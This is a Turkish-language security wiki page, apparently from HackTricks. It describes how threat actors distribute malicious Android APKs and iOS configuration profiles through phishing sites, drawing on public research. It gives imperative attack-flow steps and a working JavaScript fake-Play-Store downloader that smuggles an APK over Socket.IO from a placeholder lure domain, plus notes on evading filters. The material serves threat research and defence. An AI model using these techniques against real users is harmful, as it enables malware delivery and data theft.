# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Mobil Kimlik Avı ve Kötü Amaçlı Uygulama Dağıtımı (Android ve iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> Bu sayfa, tehdit aktörlerinin **kötü amaçlı Android APK'lerini** ve **iOS mobil yapılandırma profillerini** kimlik avı (SEO, sosyal mühendislik, sahte mağazalar, flört uygulamaları, vb.).
> Materyal, Zimperium zLabs tarafından ortaya çıkarılan SarangTrap kampanyasından (2025) ve diğer kamuya açık araştırmalardan uyarlanmıştır.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>Saldırı Akışı

1. **SEO/Kimlik Avı Altyapısı**
   * Birbirine benzeyen onlarca alan adı kaydedin (flört, bulut paylaşımı, araç servisi…).  
     – Google’da üst sıralarda yer almak için `<title>` öğesinde yerel dilde anahtar kelimeler ve emojiler kullanın.  
     – Aynı açılış sayfasında hem Android (*her ikisi* `.apk`) hem de iOS yükleme talimatlarını barındırın.
2. **İlk Aşama İndirmesi**
   * Android: *imzalanmamış* bir APK’ye veya “üçüncü taraf mağazası” APK’sine doğrudan bağlantı.  
   * iOS: `itms-services://` veya kötü amaçlı bir **mobileconfig** profiline yönlendiren düz HTTPS bağlantısı (aşağıya bakın).
3. **Android Kurulum Sonrası Davranışı**
   * C2 denetimli çalıştırma, izinlerin kötüye kullanılması, dropper atlatma yöntemleri, arka planda veri toplama ve kurulum sonrası diğer kötü amaçlı yazılım davranışları, aşağıdaki Android Kötü Amaçlı Yazılımı İstismar Sonrası sayfasında ele alınmaktadır.
4. **iOS Dağıtım Tekniği**
   * Tek bir **mobil yapılandırma profili** , cihazı “MDM” benzeri bir denetime kaydetmek için `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration` vb. isteyebilir.  
   * Sosyal mühendislik talimatları:
     1. Ayarlar’ı açın ➜ *Profil İndirildi*.
     2. *Yükle*’ye üç kez dokunun (kimlik avı sayfasındaki ekran görüntüleri).  
     3. İmzalanmamış profile güvenin ➜ saldırgan, App Store incelemesinden geçmeden *Kişiler* ve *Fotoğraflar* yetkilerini elde eder.
5. **iOS Web Clip Yükü (kimlik avı uygulaması simgesi)**
   * `com.apple.webClip.managed` yükleri, markalı bir simge/etiketle **kimlik avı URL’sini Ana Ekran’a sabitleyebilir** .
   * Web Clip’ler **tam ekran** çalışabilir (tarayıcı arayüzünü gizler) ve **kaldırılamaz** olarak işaretlenebilir; böylece simgeyi kaldırmak için kurbanın profili silmesi gerekir.<sup>[[3]](#references)</sup>
6. **Ağ Katmanı**
   * Düz HTTP; genellikle 80 numaralı bağlantı noktasında, `api.<phishingdomain>.com` gibi bir HOST başlığıyla.
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (TLS yok → kolayca fark edilir).

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Android Kötü Amaçlı Yazılımlarında İstismar Sonrası

C2, Erişilebilirlik istismarları, yer paylaşımları, ATS otomasyonu, aşamalı DEX yükleme, ücretli SMS ve kalıcılık gibi kurulum sonrası Android kötü amaçlı yazılım taktikleri için bkz.:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>Socket.IO/WebSocket Tabanlı APK Kaçakçılığı + Sahte Google Play Sayfaları

Saldırganlar, Google Play’i andıran tuzakların içine gömülü Socket.IO/WebSocket kanalları kullanarak statik APK bağlantılarının yerini giderek daha fazla alıyor. Bu yöntem, yük URL’sini gizliyor, URL/uzantı filtrelerini atlatıyor ve gerçekçi bir kurulum deneyimi sunuyor.<sup>[[2]](#references)[[4]](#references)</sup>

Gerçek saldırılarda gözlemlenen tipik istemci akışı:

<details>
<summary>Sahte Socket.IO Play indiricisi (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

Basit denetimleri neden atlatıyor:
- Statik bir APK URL’si açığa çıkmaz; yük, WebSocket çerçevelerinden bellekte yeniden oluşturulur.
- Doğrudan .apk yanıtlarını engelleyen URL/MIME/uzantı filtreleri, WebSocket/Socket.IO üzerinden tünellenen ikili verileri gözden kaçırabilir.
- WebSocket’leri çalıştırmayan tarayıcılar ve URL sanal alanları yükü alamaz.

WebSocket taktikleri ve araçları için ayrıca bkz.:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Romantizmin Karanlık Yüzü: SarangTrap Şantaj Kampanyası](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Apple aygıtları için Web Clip yükü ayarları](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [Endonezyalı ve Vietnamlı Android Kullanıcılarını Hedef Alan Bankacı Truva Atı](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
